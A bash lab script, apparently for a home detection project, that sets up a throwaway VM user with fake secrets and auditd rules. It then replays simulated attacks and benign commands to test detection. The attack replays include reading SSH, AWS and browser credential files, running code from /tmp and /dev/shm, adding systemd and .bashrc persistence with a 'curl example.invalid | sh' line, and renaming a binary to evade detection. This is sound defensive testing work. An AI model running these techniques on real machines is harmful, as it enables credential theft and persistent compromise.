#!/usr/bin/env bash
# Run as root inside a disposable Linux VM (homesoc uses the vmleash Lima VM).
# Creates a throwaway user "victim" with FAKE secrets, installs audit rules,
# runs each replay, and writes the raw audit log plus replay time windows to
# $OUT. Removes its audit rules at the end and restores any that were there.
set -euo pipefail
OUT="${1:-/tmp/homesoc-out}"
V=victim
VH=/home/$V
rm -rf "$OUT" && mkdir -p "$OUT"

if ! command -v auditctl >/dev/null; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq auditd >/dev/null
fi
systemctl start auditd 2>/dev/null || service auditd start

# ---- the victim and its fake secrets -------------------------------------
id "$V" >/dev/null 2>&1 || useradd -m -s /bin/bash "$V"
runuser -u "$V" -- bash -c '
  set -e
  mkdir -p ~/.ssh ~/.aws ~/.config/google-chrome/Default ~/.config/systemd/user ~/proj
  [ -f ~/.ssh/id_ed25519 ] || ssh-keygen -q -t ed25519 -N "" -C "homesoc fake key" -f ~/.ssh/id_ed25519
  printf "[default]\naws_access_key_id = AKIAFAKEFAKEFAKEFAKE\naws_secret_access_key = fake\n" > ~/.aws/credentials
  printf "SQLite format 3 (fake browser login database)\n" > ~/.config/google-chrome/Default/"Login Data"
  touch ~/.bashrc
  git -C ~/proj init -q 2>/dev/null || true
'
VUID=$(id -u "$V")

# ---- audit rules ------------------------------------------------------------
auditctl -l > "$OUT/rules-before.txt" 2>/dev/null || true
auditctl -w "$VH/.ssh" -p r -k homesoc_secret
auditctl -w "$VH/.aws" -p r -k homesoc_secret
auditctl -w "$VH/.config/google-chrome" -p r -k homesoc_secret
auditctl -a always,exit -F arch=b64 -S execve -F uid="$VUID" -k homesoc_exec
auditctl -w "$VH/.bashrc" -p wa -k homesoc_persist
auditctl -w "$VH/.config/systemd/user" -p wa -k homesoc_persist

LOG=/var/log/audit/audit.log
start_offset=$(stat -c %s "$LOG")
sleep 1

# ---- replays ------------------------------------------------------------------
echo "[" > "$OUT/replays.json"
first=1
replay() {  # name, kind (attack|benign), command run as the victim
  local name="$1" kind="$2" cmd="$3"
  local t0 t1 rc=0
  t0=$(date +%s.%N)
  runuser -u "$V" -- bash -c "cd ~ && $cmd" >/dev/null 2>&1 || rc=$?
  sleep 0.6
  t1=$(date +%s.%N)
  [ $first -eq 1 ] || echo "," >> "$OUT/replays.json"
  first=0
  printf '{"name": "%s", "kind": "%s", "start": %s, "end": %s, "exit": %s}' "$name" "$kind" "$t0" "$t1" "$rc" >> "$OUT/replays.json"
  sleep 0.4
}

replay script-reads-cloud-creds attack 'python3 -c "open(\"/home/victim/.aws/credentials\").read()"'
replay tmp-binary-reads-ssh-key attack 'cp /bin/cat /tmp/updater && /tmp/updater ~/.ssh/id_ed25519'
replay browser-db-copied-to-tmp attack 'python3 -c "import shutil; shutil.copy(\"/home/victim/.config/google-chrome/Default/Login Data\", \"/tmp/ld\")"'
replay exec-from-dev-shm attack 'cp /bin/true /dev/shm/.x && /dev/shm/.x'
replay systemd-user-persistence attack 'printf "[Service]\nExecStart=/tmp/updater\n" > ~/.config/systemd/user/updater.service'
replay bashrc-download-and-run attack 'echo "curl -s http://example.invalid/x | sh" >> ~/.bashrc'
replay renamed-reader-evasion attack 'mkdir -p ~/.local/bin && cp /bin/cat ~/.local/bin/ssh && ~/.local/bin/ssh ~/.ssh/id_ed25519'
replay ssh-keygen-fingerprint benign 'ssh-keygen -l -f ~/.ssh/id_ed25519'
replay git-status benign 'git -C ~/proj status'
replay write-notes-file benign 'echo hello > ~/notes.txt'
echo "]" >> "$OUT/replays.json"

sleep 1
tail -c +"$((start_offset + 1))" "$LOG" > "$OUT/audit.log"

# ---- clean up -------------------------------------------------------------------
auditctl -D >/dev/null
if [ -s "$OUT/rules-before.txt" ] && ! grep -q "No rules" "$OUT/rules-before.txt"; then
  while read -r rule; do auditctl $rule >/dev/null 2>&1 || true; done < "$OUT/rules-before.txt"
fi
rm -f /tmp/updater /tmp/ld /dev/shm/.x
chmod -R a+r "$OUT"
echo "lab done: $(wc -l < "$OUT/audit.log") audit lines, $(grep -c '"name"' "$OUT/replays.json") replays"
